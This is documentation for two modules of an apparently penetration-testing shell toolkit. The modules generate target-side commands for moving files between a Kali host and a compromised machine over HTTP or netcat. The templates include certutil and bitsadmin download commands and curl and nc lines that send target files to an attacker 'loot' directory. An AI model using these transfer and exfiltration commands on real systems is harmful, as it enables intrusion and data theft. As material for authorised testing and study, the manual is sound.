# Loadable modules

A module is a loadable Zsh feature package stored under `II_MODULE_DIR`,
defaulting to `${II_ROOT}/module`. Modules are public commands owned by the Zsh
runtime; this route never starts the Go combo helper. Bundled modules follow the
`fast-<transport>-cmdgen` naming: [fast-http-cmdgen](#fast-http-cmdgen) and
[fast-nc-cmdgen](#fast-nc-cmdgen).

## Public interface

| Command | Behavior |
| --- | --- |
| `ii m` | Module help (same as `ii m -h`) |
| `ii m -h`, `ii m --help` | Module help via the normal help route |
| `ii ml [PATTERN]` | List modules; `PATTERN` filters names case-insensitively |
| `ii m ls [PATTERN]` | Same listing as `ii ml` |
| `ii m NAME [ARGS...]` | Invoke module `NAME`, passing all remaining arguments through |

`ii m ls` prints two lines per module: the name (blue when colors are enabled)
and its description text. A missing description prints an empty second line.
The name `ls` is reserved for listing. `-h`/`--help` anywhere in the argument
list is owned by ii help routing, not the module.

Status codes: unknown module name, invalid identity, or a missing entry
function return 2 with a stderr diagnostic; a missing module directory returns
1; runtime failures inside a module use the status the module returns.

## Module file contract

| Element | Rule |
| --- | --- |
| Location | `II_MODULE_DIR/NAME.zsh`, one file per module, no subdirectories in v1 |
| Name | `[a-z0-9]+(-[a-z0-9]+)*`; the basename without `.zsh` |
| Identity | First line is exactly `# ii-module: NAME` |
| Description | Optional first `# description:` line inside the leading comment block |
| Entry | Defines function `ii_module_NAME_run()` (dashes become underscores) |

Discovery lists regular, non-hidden `*.zsh` files sorted by name; symlinks and
other file types are ignored. A module loads lazily on first invocation: the
file is sourced once per shell, then the entry function runs in the calling
shell, so variable, cwd, and function changes persist (same ownership model as
ordinary payload execution). External binaries a module needs are checked at
invocation time, not at plugin load.

Persistent module state belongs in files under `$HOME/.config/ii/module/NAME/`,
not in tmux session variables: session `ii_*` values are the shared operational
store and are session-scoped, while module configuration is machine-local.

## Shared local-file picker (core)

Both bundled modules let the operator choose a local file (`lfile`) through one
shared fzf picker that lives in the core runtime, not in the modules:
`ii_zsh_pick_local_file <namespace> [label:pattern ...]` in
[ordinary_pick.zsh](../src/zsh/lib/ordinary_pick.zsh). It is sourced into every
ii shell and returns the selected path in `REPLY` (status 1 on cancel or when
fzf is missing).

The picker has two entry kinds: saved bins from
`$HOME/.config/ii/module/<namespace>/bins.tsv` (label and path, editable with
`a` add / `e` edit path / `d` delete) and the keyword entries passed by the
caller. Enter on a keyword runs `locate` over its pattern and opens a second
fzf over the results; the selection becomes the picked file. `locate` is a hard
dependency for that path. Non-tty shells drive its prompts through the
`II_PICK_PROMPTS` test hook (newline-separated answers).

## fast-http-cmdgen

Fast HTTP file delivery in both directions. `upload` serves a Kali file and
prints the target-side download command; `download` runs `uploadserver` on Kali
and prints the target-side upload command so the target pushes a file back.

```text
ii m fast-http-cmdgen upload   --shell (cmd|powershell|bash) [--lfile PATH] [--rdir DIR] [--lport N]
ii m fast-http-cmdgen download --shell (cmd|powershell|bash) [--rfile PATH] [--ldir DIR] [--lport N]
```

`--shell` selects the target shell and is required. It chooses the printed
command block, the default `rdir`, and the path-joining style:

| Shell | Printed commands | Default rdir | RFILE join |
| --- | --- | --- | --- |
| `cmd` | certutil, bitsadmin, iwr (via powershell.exe), wget.exe, curl.exe | `%TEMP%` | backslash |
| `powershell` | Invoke-WebRequest, curl.exe | `$env:temp` | backslash, PS-expanding double quotes |
| `bash` | wget, curl | `/tmp` | forward slash |

Variable resolution for `lfile`, `rdir`, and `lport` is explicit flag first,
then the lowercase shell variable, then the live tmux `ii_` value. `lhost`
resolves the same way and is required; a missing `lhost` fails before any port
work. When `rdir` falls back to its shell default, an interactive shell prompts
for confirmation (Enter accepts, typing replaces it); non-interactive shells use
the resolved value without prompting.

Port policy: an explicit `lport` is used as-is and fails if occupied or
unbindable. Without one, ports 80 through 84 are probed in order with a real
bind test; the first free port wins. If all five fail, upload reports each port's
reason (in use / permission denied) and returns 1. Binding below 1024 requires
root or `net.ipv4.ip_unprivileged_port_start` at or below the port.

With no `lfile`, the shared core picker opens with saved bins from
`$HOME/.config/ii/module/fast-http-cmdgen/bins.tsv` and the module's keywords
(`nc64`, `nc32`, `kerberoas`).

The server is `python3 -m http.server PORT --bind 0.0.0.0 --directory DIR` in
the foreground, where DIR is the directory containing `lfile`; it serves that
whole directory (with listing) until Ctrl-C. The filename in the URL is
percent-encoded for space, `#`, `?`, and `&`.

### Download

`ii m fast-http-cmdgen download` is the reverse direction: Kali runs
`uploadserver` and the target pushes a file back. `--rfile` is the target file
path (flag first, then the lowercase shell variable, then the live tmux `ii_`
value) and is required; a bare filename is joined with the shell-default dir
(`%TEMP%`, `$env:temp`, or `/tmp`) and confirmed when interactive. The printed
command is `curl.exe -F "files=@<rfile>" <url>/upload` for `cmd`/`powershell`
and `curl -F ...` for `bash`.

The server is `uploadserver PORT --bind 0.0.0.0 --directory <ldir>` in the
foreground, where `<ldir>` defaults to `$PWD/ii-loot` (created if missing) and
is overridable with `--ldir`; it runs until Ctrl-C. Name collisions use
uploadserver's native auto-rename (`name (1).ext`, `name (2).ext`); no custom
renaming is applied. The module resolves the binary through `command -v` with a
`$HOME/.local/bin` fallback because that location is not on non-interactive
PATHs. Port policy and `lhost` resolution match upload.

On the Kali command line, quote Windows `rfile` values that contain backslashes
(e.g. `--rfile '%TEMP%\x.exe'`) so the shell does not consume them; an unquoted
backslash path can lose its separator and be misread as a bare filename.

Sources: [fast-http-cmdgen module](../src/module/fast-http-cmdgen.zsh),
[contract](../test/contract/fast-http-cmdgen).

## fast-nc-cmdgen

Netcat file delivery in both directions, for targets where HTTP is filtered or
noisy. `upload` runs a local `nc` listener that streams a Kali file to the
target and prints the target-side receive command; `download` prints the
target-side send command and receives into `$PWD/ii-loot`.

```text
ii m fast-nc-cmdgen upload   --shell (cmd|powershell|bash) --nc-path PATH [--lfile P] [--rdir D] [--lport N]
ii m fast-nc-cmdgen download --shell (cmd|powershell|bash) --nc-path PATH [--rfile P] [--ldir D] [--lport N]
```

`--nc-path` is the nc location **on the target** (flag first, then the lowercase
shell variable `nc_path`, then the live tmux `ii_` value) and is required; there
is no picker for it. The Kali-side listener always uses `nc` from PATH.

| Shell | Target command (upload / download) | Notes |
| --- | --- | --- |
| `cmd` | `<nc> LHOST PORT > rdir\file` / `<nc> -q 0 LHOST PORT < rfile` | backslash paths |
| `powershell` | `cmd /c "<nc> LHOST PORT > ..."` / `cmd /c "<nc> -q 0 LHOST PORT < ..."` | wrapped in `cmd /c`: PS 5.1 `>` is UTF-16LE Out-File (corrupts binaries) and `<` input redirect is unsupported |
| `bash` | `<nc> LHOST PORT > rdir/file` / `<nc> -q 0 LHOST PORT < rfile` | forward slashes |

The download target command carries `-q 0` because traditional nc does not
half-close on stdin EOF: without it the sender (and therefore the Kali
listener) hangs after the transfer. The upload target needs no flag; it exits
when the Kali listener closes.

Variable resolution, the interactive default-`rdir` confirmation, and the
required `lhost` follow fast-http-cmdgen. With no `lfile`, the shared core
picker opens with saved bins from
`$HOME/.config/ii/module/fast-nc-cmdgen/bins.tsv` and the same keywords
(`nc64`, `nc32`, `kerberoas`).

Port policy: an explicit `lport` is used as-is and fails if occupied or
unbindable. Without one, a non-contiguous list of common nc/reverse-shell ports
is probed in order with a real bind test: 443, 1234, 4444, 8000, 8888, and
9000-9004; the first free port wins. If all fail, the module reports each
port's reason and returns 1.

The Kali listener is traditional netcat with `-q 0`: `nc -l -p PORT -q 0 < lfile`
(upload) or `nc -l -p PORT -q 0 > outfile` (download), in the foreground.
Verified on Kali nc v1.10: upload auto-exits both sides after the file is fully
sent; download auto-exits both sides once the target's `-q 0` sender quits.
Ctrl-C aborts at any time. Upload prints the local file's byte count (`wc -c`)
before listening; comparing it against the target file size verifies a complete
transfer.

Download lands in `$PWD/ii-loot` (created if missing), overridable with
`--ldir`. Unlike uploadserver, the nc listener writes one file per invocation,
so the module applies the same `(N)` auto-rename scheme itself: an existing
`report.exe` yields `report (1).exe`, then `report (2).exe`, and so on.

Sources: [fast-nc-cmdgen module](../src/module/fast-nc-cmdgen.zsh),
[contract](../test/contract/fast-nc-cmdgen).

## Configuration

| Setting | Default / effect |
| --- | --- |
| `II_MODULE_DIR` | `${II_ROOT}/module`; set before sourcing to use another root. The root is replaced, not merged with the bundled directory. |
| `II_PICK_STATE_DIR` | `$HOME/.config/ii/module`; state root for the shared picker (per-module `bins.tsv` under `<dir>/<namespace>/`). Test hook. |

Sources: [module framework](../src/zsh/lib/ordinary_module.zsh),
[shared picker](../src/zsh/lib/ordinary_pick.zsh),
[dispatch](../src/zsh/lib/ordinary_runtime.zsh),
[static help](../help/module.txt),
[contract](../test/contract/module).
